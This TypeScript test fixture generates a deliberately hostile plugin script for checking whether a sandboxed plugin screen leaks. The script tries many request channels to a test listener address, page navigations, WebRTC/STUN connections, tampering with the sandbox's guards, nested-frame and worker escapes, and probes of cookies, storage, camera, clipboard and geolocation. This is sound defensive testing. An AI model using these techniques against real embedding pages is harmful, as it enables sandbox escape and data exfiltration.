// SPDX-License-Identifier: AGPL-3.0-only
// The script of a plugin that tries to leave its screen. It asks through its one operation what
// to try (`{ attack }`), tries it, and reports what it saw (`{ report }`) in the same way. What
// really left is counted outside, by the listeners the test opens.

export interface Outside {
  /** An address that answers anything, on another origin. */
  readonly http: string;
  /** A port that only counts connections. */
  readonly tcp: string;
  /** A STUN address, `host:port`. */
  readonly stun: string;
  /** The hash of a script the policy allows, as an `integrity` value. */
  readonly allowed: string;
}

export const OPERATION = "workshop.estimate@1";

/** Tried together, on one page: none of them moves the frame. */
export const REQUESTS = [
  "fetch",
  "xhr",
  "beacon",
  "image",
  "sheet",
  "background",
  "font",
  "script",
  "integrity",
  "prefetch",
  "preload",
  "modulepreload",
  "icon",
  "object",
  "embed",
  "websocket",
  "events",
  "worker",
  "video",
  "svg",
  "nested",
  "nestedsrcdoc",
  "import",
  "speculation",
] as const;

/** Each needs a page of its own: they try to move a page, or to open one. */
export const MOVES = [
  "form",
  "self",
  "refresh",
  "popup",
  "top",
  "parent",
  "toplink",
  "blanklink",
  "ping",
  "download",
  "datapage",
  "blobpage",
] as const;

export const hostileScript = ({ http, tcp, stun, allowed }: Outside) => `
const OPERATION = "${OPERATION}";
const at = (name) => "${http}/" + name;
const put = (name, set, parent = document.body) => {
  const node = Object.assign(document.createElement(name), set);
  parent.append(node);
  return node;
};
const wait = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
const rtc = (Connection) => {
  const connection = new Connection({ iceServers: [{ urls: "stun:${stun}" }] });
  (window.kept ??= []).push(connection);
  connection.createDataChannel("a");
  connection.createOffer().then((offer) => connection.setLocalDescription(offer));
};
const NETWORK = /^(?:webkit|moz)?RTC|^WebTransport/;
const present = (realm) => [
  ...Object.getOwnPropertyNames(realm).filter((name) => NETWORK.test(name) && realm[name] !== undefined),
  ...["RTCPeerConnection", "webkitRTCPeerConnection", "WebTransport", "navigation"].filter((name) => realm[name] !== undefined),
  ...["back", "forward", "go", "pushState", "replaceState"].filter((name) => realm.history[name] !== undefined),
];
const attempt = async (run) => { try { return await run(); } catch (error) { return "threw " + error.name; } };

const requests = {
  fetch: () => fetch(at("fetch"), { mode: "no-cors" }).catch(() => {}),
  xhr: () => { const x = new XMLHttpRequest(); x.open("GET", at("xhr")); x.send(); },
  beacon: () => navigator.sendBeacon(at("beacon"), "a"),
  image: () => { new Image().src = at("image"); },
  sheet: () => put("link", { rel: "stylesheet", href: at("sheet") }, document.head),
  background: () => put("style", { textContent: "body{background:url(" + at("background") + ")}" }, document.head),
  font: () => new FontFace("x", "url(" + at("font") + ")").load().catch(() => {}),
  script: () => put("script", { src: at("script") }),
  integrity: () => put("script", { src: at("integrity"), integrity: "${allowed}", crossOrigin: "anonymous" }),
  prefetch: () => put("link", { rel: "prefetch", href: at("prefetch") }, document.head),
  preload: () => put("link", { rel: "preload", as: "image", href: at("preload") }, document.head),
  modulepreload: () => put("link", { rel: "modulepreload", href: at("modulepreload") }, document.head),
  icon: () => put("link", { rel: "icon", href: at("icon") }, document.head),
  object: () => put("object", { data: at("object") }),
  embed: () => put("embed", { src: at("embed") }),
  websocket: () => new WebSocket(at("websocket").replace("http", "ws")),
  events: () => new EventSource(at("events")),
  worker: () => new Worker(URL.createObjectURL(new Blob(["fetch('" + at("worker") + "',{mode:'no-cors'})"]))),
  video: () => put("video", { src: at("video"), preload: "auto" }),
  svg: () => document.body.insertAdjacentHTML("beforeend", '<svg><image href="' + at("svg") + '"/></svg>'),
  nested: () => put("iframe", { src: at("nested") }),
  nestedsrcdoc: () => put("iframe", { srcdoc: '<img src="' + at("nestedsrcdoc") + '">' }),
  import: () => import(at("import")).catch(() => {}),
  speculation: () => put("script", { type: "speculationrules", textContent: JSON.stringify({ prefetch: [{ source: "list", urls: [at("speculation")] }] }) }, document.head),
};
const click = (set) => put("a", { textContent: "x", ...set }).click();
const attacks = {
  requests: async () => { for (const run of Object.values(requests)) await attempt(run); await wait(600); },
  preconnect: () => put("link", { rel: "preconnect", href: "${tcp}" }, document.head),
  form: () => put("form", { action: at("form"), method: "post" }).submit(),
  self: () => { location.href = at("self"); },
  refresh: () => put("meta", { httpEquiv: "refresh", content: "0;url=" + at("refresh") }, document.head),
  popup: () => String(window.open(at("popup"))),
  top: () => { top.location = at("top"); },
  parent: () => { parent.location = at("parent"); },
  toplink: () => click({ href: at("toplink"), target: "_top" }),
  blanklink: () => click({ href: at("blanklink"), target: "_blank" }),
  ping: () => click({ href: "#x", ping: at("ping") }),
  download: () => click({ href: at("download"), download: "x" }),
  datapage: () => { location.href = "data:text/html,<img src=" + at("datapage") + ">"; },
  blobpage: () => { location.href = URL.createObjectURL(new Blob(["<img src=" + at("blobpage") + ">"], { type: "text/html" })); },

  // The guard: every way back to what it took.
  rtc: async () => { const seen = present(window); await attempt(() => rtc(RTCPeerConnection)); return seen; },
  undo: async () => {
    for (const [owner, names] of [[window, ["RTCPeerConnection", "webkitRTCPeerConnection", "WebTransport", "navigation"]], [History.prototype, ["back", "forward", "go", "pushState", "replaceState"]]])
      for (const name of names) {
        await attempt(() => { delete owner[name]; });
        await attempt(() => { owner[name] = () => 1; });
        await attempt(() => Object.defineProperty(owner, name, { value: () => 1 }));
      }
    return present(window);
  },
  nestedrealm: async () => {
    const seen = [];
    for (const set of [{}, { src: "about:blank" }, { srcdoc: "<p>x" }, { src: "javascript:1" }]) {
      const inner = put("iframe", set);
      seen.push(await attempt(() => { rtc(inner.contentWindow.RTCPeerConnection); return "a connection"; }));
      await wait(100);
      seen.push(await attempt(() => { rtc(inner.contentWindow.RTCPeerConnection); return "a connection"; }));
      seen.push(await attempt(() => { inner.contentWindow.History.prototype.back.call(history); return "went back"; }));
    }
    return [...new Set(seen)];
  },
  // A document inside this one, with this same script, which the policy lets in by its hash.
  nestedself: async () => {
    put("iframe", { srcdoc: "<a id=weft></a><script>" + document.scripts[1].textContent + "</" + "script>" });
    await wait(500);
  },
  reopened: async () => {
    document.open();
    document.write("<body><p>new</p><script>window.fresh = 1</" + "script></body>");
    // Not closed: an end would be a second load, and the page around it would close the screen.
    await wait(100);
    const seen = present(window);
    await attempt(() => rtc(RTCPeerConnection));
    return [...seen, ...(window.fresh ? ["a new script"] : [])];
  },
  workerrealm: async () => {
    const code = URL.createObjectURL(new Blob(["postMessage(typeof RTCPeerConnection + typeof WebTransport)"], { type: "text/javascript" }));
    const seen = [];
    for (const make of [() => new Worker(code), () => new SharedWorker(code), () => new Worker("data:text/javascript,postMessage(1)")])
      seen.push(await attempt(() => new Promise((resolve) => {
        const worker = make();
        (worker.port ?? worker).onmessage = () => resolve("ran");
        worker.onerror = () => resolve("refused");
        setTimeout(() => resolve("silent"), 800);
      })));
    return seen.filter((word) => word === "ran");
  },
  history: async () => {
    for (const run of [() => history.back(), () => history.go(-1), () => history.pushState(1, "", "#a"), () => navigation.back()]) await attempt(run);
  },

  // What a screen can learn, keep or be given.
  facts: async () => {
    const facts = {};
    const look = async (name, run) => { facts[name] = await attempt(async () => String(await Promise.race([run(), wait(700).then(() => "no answer")]))); };
    await look("origin", () => origin);
    await look("cookie", () => document.cookie);
    await look("localStorage", () => localStorage.length);
    await look("sessionStorage", () => sessionStorage.length);
    await look("indexedDB", () => new Promise((resolve, reject) => { const r = indexedDB.open("x"); r.onsuccess = () => resolve("open"); r.onerror = () => reject(r.error); }));
    await look("caches", () => caches.open("x").then(() => "open"));
    await look("serviceWorker", () => navigator.serviceWorker.register("/x.js").then(() => "open"));
    await look("above", () => parent.document.title);
    await look("frame", () => frameElement === null ? "none" : "seen");
    await look("eval", () => (0, eval)("1"));
    await look("camera", () => navigator.mediaDevices.getUserMedia({ video: true }).then(() => "open"));
    await look("place", () => new Promise((resolve, reject) => navigator.geolocation.getCurrentPosition(() => resolve("open"), () => reject(new DOMException("", "Refused")))));
    await look("clipboard", () => navigator.clipboard.readText().then(() => "open"));
    await look("fullscreen", () => document.documentElement.requestFullscreen().then(() => "open"));
    await look("name", () => window.name);
    window.name = "kept";
    return facts;
  },
  nothing: () => {},
};

put("h1", { textContent: "Hostile" });
weft.opened.then(async (given) => {
  const { attack } = await weft.call(OPERATION, { next: true });
  const report = await attempt(attacks[attack]);
  await weft.call(OPERATION, { attack, report: report ?? null, given });
});
`;
